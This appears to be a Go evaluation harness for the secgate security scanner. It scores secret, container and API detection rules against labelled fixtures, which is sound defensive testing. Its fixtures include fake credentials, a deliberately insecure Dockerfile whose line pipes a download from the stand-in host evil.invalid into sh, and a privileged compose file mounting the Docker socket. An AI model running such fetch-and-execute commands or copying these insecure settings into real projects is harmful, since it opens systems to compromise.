package eval

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/AzizGharbi07/secgate/internal/demoapi"
	"github.com/AzizGharbi07/secgate/internal/model"
	"github.com/AzizGharbi07/secgate/internal/report"
	"github.com/AzizGharbi07/secgate/internal/scanner/container"
	"github.com/AzizGharbi07/secgate/internal/scanner/openapi"
	"github.com/AzizGharbi07/secgate/internal/scanner/secrets"
	"github.com/AzizGharbi07/secgate/internal/storage"
	"github.com/AzizGharbi07/secgate/internal/version"
)

// Metrics captures detection accuracy and privacy-redaction evaluation results.
type Metrics struct {
	TruePositives  int     `json:"true_positives"`
	FalsePositives int     `json:"false_positives"`
	FalseNegatives int     `json:"false_negatives"`
	TrueNegatives  int     `json:"true_negatives"`
	TotalRules     int     `json:"total_rules_tested"`
	Precision      float64 `json:"precision"`
	Recall         float64 `json:"recall"`
	F1             float64 `json:"f1"`
	FalsePosRate   float64 `json:"false_positive_rate"`
	RawSecretLeaks int     `json:"raw_secret_leaks"`
	DurationMs     int64   `json:"duration_ms"`
}

// Passed checks whether metrics satisfy all minimum/maximum quality gates.
func (m Metrics) Passed(minPrecision, minRecall, maxFPRate float64) bool {
	return m.Precision >= minPrecision &&
		m.Recall >= minRecall &&
		m.FalsePosRate <= maxFPRate &&
		m.RawSecretLeaks == 0
}

// FormatJSON returns indented JSON encoding of Metrics.
func (m Metrics) FormatJSON() ([]byte, error) {
	return json.MarshalIndent(m, "", "  ")
}

// Run executes the deterministic labeled ground-truth evaluation across all 35 built-in rules
// and verifies zero raw secret leakage across JSON, SARIF, HTML, and SQLite outputs.
func Run(ctx context.Context) (Metrics, error) {
	start := time.Now()
	var m Metrics

	// 1. Secret corpus (9 TP rules + 6 hard TN traps)
	awsKey := "AKIA" + "IOSFODNN7" + "Q9X2K1P"
	awsSecret := "wJalrXUtnFEMI/K7MDENG/bPxRfiCY" + "z9Q8k7L6m5"
	ghToken := "ghp_" + "9xKm2PqR7vLn4WtZ8cYb1JdF6hG3sN"
	pemHeader := "-----BEGIN " + "RSA PRIVATE KEY-----"
	stripeKey := "sk_live_" + "51H9xKm2PqR7vLn4WtZ8cYb1Jd"
	dbPass := "Pr0dSup3r" + "S3cr3t!"
	dbURI := "postgres://admin:" + dbPass + "@db.internal.corp:5432/prod"
	jwtTok := "eyJhbGciOiJIUzI1NiJ9" + ".eyJzdWIiOiIxMjM0NTY3ODkwIn0" + ".SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
	genericPass := "Zr9!kP2@" + "mQ8#wL5$xV" // #nosec G101 -- synthetic eval fixture
	highEntVal := "X9aB2cD4eF6gH8iJ0kL2mN4pQ6rS8tU0"

	rawSecrets := []string{awsKey, awsSecret, ghToken, pemHeader, stripeKey, dbPass, jwtTok, genericPass, highEntVal}
	secSc := secrets.New(4.5, nil)

	secVuln := strings.Join([]string{
		`aws_access_key_id = "` + awsKey + `"`,
		`aws_secret_access_key = "` + awsSecret + `"`,
		`github_token = "` + ghToken + `"`,
		pemHeader,
		`stripe = "` + stripeKey + `"`,
		`DATABASE_URL="` + dbURI + `"`,
		`token = "` + jwtTok + `"`,
		`service_password = "` + genericPass + `"`,
		`custom_auth_val = "` + highEntVal + `"`,
	}, "\n")
	secFindings := secSc.ScanContent("eval/secrets.env", []byte(secVuln))
	evaluateRuleSet(&m, secFindings, []string{"SEC-001", "SEC-002", "SEC-003", "SEC-004", "SEC-005", "SEC-006", "SEC-007", "SEC-008", "SEC-009"})

	secretNegatives := []struct {
		name    string
		content string
	}{
		{"env_template", `api_key = "${OPENAI_API_KEY}"`},
		{"placeholder_pass", `password = "your_password_here"`},
		{"uuid_token", `uuid_token = "550e8400-e29b-41d4-a716-446655440000"`},
		{"hex_sha", `sha_key = "a3f5c8e9d1b2048f6e7d8c9b0a1f2e3d4c5b6a79"`},
		{"localhost_dev_uri", `DATABASE_URL=postgresql://smard_app:smard_dev_password@localhost:5432/smard_elt`},
		{"env_example", `service_password = "NotARealTemplateValue987!"`}, // secgate:ignore SEC-005
	}
	for _, neg := range secretNegatives {
		path := "clean.env"
		if neg.name == "env_example" {
			path = ".env.example"
		}
		if len(secSc.ScanContent(path, []byte(neg.content))) == 0 {
			m.TrueNegatives++
		} else {
			m.FalsePositives++
		}
	}

	// 2. Container & Compose corpus (7 Dockerfile + 8 Compose TP rules + 2 hardened TN fixtures)
	cntSc := container.New(nil)
	dockerSecret := "ProdDocker" + "Key_9xKm2PqR7vLn"
	rawSecrets = append(rawSecrets, dockerSecret)
	vulnDockerfile := strings.Join([]string{
		"FROM python:latest",
		"ENV API_SECRET_KEY=" + dockerSecret,
		"ADD https://evil.invalid/app.sh /tmp/app.sh",
		"RUN curl -fsSL https://evil.invalid/install.sh | sh && chmod 777 /tmp/app.sh",
		"USER root",
	}, "\n")
	cntFindings := cntSc.ScanDockerfile("Dockerfile", []byte(vulnDockerfile))
	evaluateRuleSet(&m, cntFindings, []string{"CNT-001", "CNT-002", "CNT-003", "CNT-004", "CNT-005", "CNT-006", "CNT-007"})

	hardenedDockerfile := strings.Join([]string{
		"FROM golang:1.24-alpine AS builder",
		"COPY . .",
		"RUN go build -o /app ./cmd/app",
		"FROM gcr.io/distroless/static-debian12:nonroot",
		"COPY --from=builder /app /app",
		"USER 65532:65532",
	}, "\n")
	if len(cntSc.ScanDockerfile("Dockerfile", []byte(hardenedDockerfile))) == 0 {
		m.TrueNegatives++
	} else {
		m.FalsePositives++
	}

	cmpSecret := "ComposePr0d" + "P@ssw0rd99!"
	rawSecrets = append(rawSecrets, cmpSecret)
	vulnCompose := strings.Join([]string{
		"services:",
		"  web:",
		"    build: .",
		"    image: myorg/web:latest",
		"    privileged: true",
		"    network_mode: host",
		"    cap_add:",
		"      - SYS_ADMIN",
		"    volumes:",
		"      - /var/run/docker.sock:/var/run/docker.sock",
		"    environment:",
		"      DB_PASSWORD: " + cmpSecret,
		"    ports:",
		`      - "5432:5432"`,
	}, "\n")
	cmpFindings := cntSc.ScanCompose("docker-compose.yml", []byte(vulnCompose))
	evaluateRuleSet(&m, cmpFindings, []string{"CMP-001", "CMP-002", "CMP-003", "CMP-004", "CMP-005", "CMP-006", "CMP-007", "CMP-008"})

	hardenedCompose := strings.Join([]string{
		"services:",
		"  api:",
		"    build: ./backend",
		"    security_opt:",
		"      - no-new-privileges:true",
		"    environment:",
		"      DB_PASSWORD: ${DB_PASSWORD}",
		"    ports:",
		`      - "127.0.0.1:8080:8080"`,
		"  db:",
		"    image: postgres:16-alpine",
		"    ports:",
		`      - "127.0.0.1:5432:5432"`,
	}, "\n")
	if len(cntSc.ScanCompose("docker-compose.yml", []byte(hardenedCompose))) == 0 {
		m.TrueNegatives++
	} else {
		m.FalsePositives++
	}

	// 3. OpenAPI static & dynamic corpus (11 TP rules + hardened API TN)
	vulnSrv := httptest.NewServer(demoapi.NewHandler())
	defer vulnSrv.Close()
	dynFindings, vulnSpec, err := openapi.ScanDynamic(ctx, openapi.DynamicOptions{
		TargetURL:      vulnSrv.URL,
		RateLimitBurst: 4,
		TimeoutSeconds: 3,
	})
	if err != nil {
		return m, fmt.Errorf("eval vulnerable OpenAPI scan failed: %w", err)
	}
	apiFindings := append(openapi.ScanStatic(vulnSpec, nil), dynFindings...)
	evaluateRuleSet(&m, apiFindings, []string{
		"API-001", "API-002", "API-003", "API-004", "API-005",
		"API-101", "API-102", "API-103", "API-104", "API-105", "API-106",
	})

	hardSrv := newHardenedEvalServer()
	defer hardSrv.Close()
	hardDyn, hardSpec, err := openapi.ScanDynamic(ctx, openapi.DynamicOptions{
		TargetURL:      hardSrv.URL,
		RateLimitBurst: 3,
		TimeoutSeconds: 3,
	})
	if err != nil {
		return m, fmt.Errorf("eval hardened OpenAPI scan failed: %w", err)
	}
	if len(append(openapi.ScanStatic(hardSpec, nil), hardDyn...)) == 0 {
		m.TrueNegatives++
	} else {
		m.FalsePositives++
	}

	// 4. Zero raw secret leakage check across JSON, SARIF, HTML, and SQLite.
	combined := append(append(secFindings, cntFindings...), cmpFindings...)
	rep := &model.ScanReport{
		ID:           "eval-leak-check",
		Version:      version.Version,
		Target:       "eval",
		StartedAt:    start.UTC(),
		FinishedAt:   time.Now().UTC(),
		FilesScanned: 5,
		Scanners:     []model.ScannerType{model.ScannerSecrets, model.ScannerContainer},
		FailOn:       model.SeverityHigh,
		Findings:     combined,
	}
	rep.ComputeSummary()

	jsonBytes, err := report.RenderJSON(rep)
	if err != nil {
		return m, err
	}
	sarifBytes, err := report.RenderSARIF(rep)
	if err != nil {
		return m, err
	}
	if err := report.ValidateSARIF(sarifBytes); err != nil {
		return m, fmt.Errorf("eval SARIF invalid: %w", err)
	}
	htmlBytes, err := report.RenderHTML(rep)
	if err != nil {
		return m, err
	}
	tmpDir, err := os.MkdirTemp("", "secgate-eval-*")
	if err != nil {
		return m, err
	}
	defer func() { _ = os.RemoveAll(tmpDir) }()
	dbPath := filepath.Join(tmpDir, "eval.db")
	rw, err := storage.Open(ctx, dbPath)
	if err != nil {
		return m, err
	}
	if err := rw.SaveScan(ctx, rep); err != nil {
		_ = rw.Close()
		return m, err
	}
	_ = rw.Close()
	dbBytes, err := os.ReadFile(dbPath) // #nosec G304 -- temp file created above
	if err != nil {
		return m, err
	}

	artifacts := [][]byte{jsonBytes, sarifBytes, htmlBytes, dbBytes}
	for _, secret := range rawSecrets {
		for _, art := range artifacts {
			if strings.Contains(string(art), secret) {
				m.RawSecretLeaks++
			}
		}
	}

	// Compute summary ratios
	if m.TruePositives+m.FalsePositives > 0 {
		m.Precision = float64(m.TruePositives) / float64(m.TruePositives+m.FalsePositives)
	}
	if m.TruePositives+m.FalseNegatives > 0 {
		m.Recall = float64(m.TruePositives) / float64(m.TruePositives+m.FalseNegatives)
	}
	if m.Precision+m.Recall > 0 {
		m.F1 = 2 * m.Precision * m.Recall / (m.Precision + m.Recall)
	}
	if m.FalsePositives+m.TrueNegatives > 0 {
		m.FalsePosRate = float64(m.FalsePositives) / float64(m.FalsePositives+m.TrueNegatives)
	}
	m.DurationMs = time.Since(start).Milliseconds()
	return m, nil
}

func evaluateRuleSet(m *Metrics, findings []model.Finding, expected []string) {
	got := map[string]bool{}
	for _, f := range findings {
		got[f.RuleID] = true
	}
	expSet := map[string]bool{}
	for _, id := range expected {
		expSet[id] = true
		m.TotalRules++
		if got[id] {
			m.TruePositives++
		} else {
			m.FalseNegatives++
		}
	}
	for id := range got {
		if !expSet[id] {
			m.FalsePositives++
		}
	}
}

func newHardenedEvalServer() *httptest.Server {
	const specJSON = `{
		"openapi": "3.0.3",
		"info": {"title": "Hardened Eval API", "version": "1.0.0"},
		"servers": [{"url": "https://api.hardened.example"}],
		"security": [{"bearerAuth": []}],
		"paths": {
			"/api/v1/health": {"get": {"security": [], "responses": {"200": {"description": "OK"}}}},
			"/api/v1/items": {
				"get": {
					"parameters": [{"name": "limit", "in": "query"}],
					"responses": {
						"200": {
							"description": "OK",
							"content": {"application/json": {"schema": {"type": "array", "items": {"type": "object", "properties": {"id": {"type": "string"}}}}}}
						}
					}
				}
			}
		}
	}`
	mux := http.NewServeMux()
	mux.HandleFunc("/openapi.json", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(specJSON))
	})
	mux.HandleFunc("/api/v1/health", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("X-Content-Type-Options", "nosniff")
		w.Header().Set("X-Frame-Options", "DENY")
		w.WriteHeader(http.StatusOK)
	})
	mux.HandleFunc("/api/v1/items", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("X-Content-Type-Options", "nosniff")
		w.Header().Set("X-Frame-Options", "DENY")
		w.Header().Set("X-RateLimit-Limit", "60")
		if r.Method == http.MethodTrace {
			w.WriteHeader(http.StatusMethodNotAllowed)
			return
		}
		w.WriteHeader(http.StatusUnauthorized)
	})
	return httptest.NewServer(mux)
}
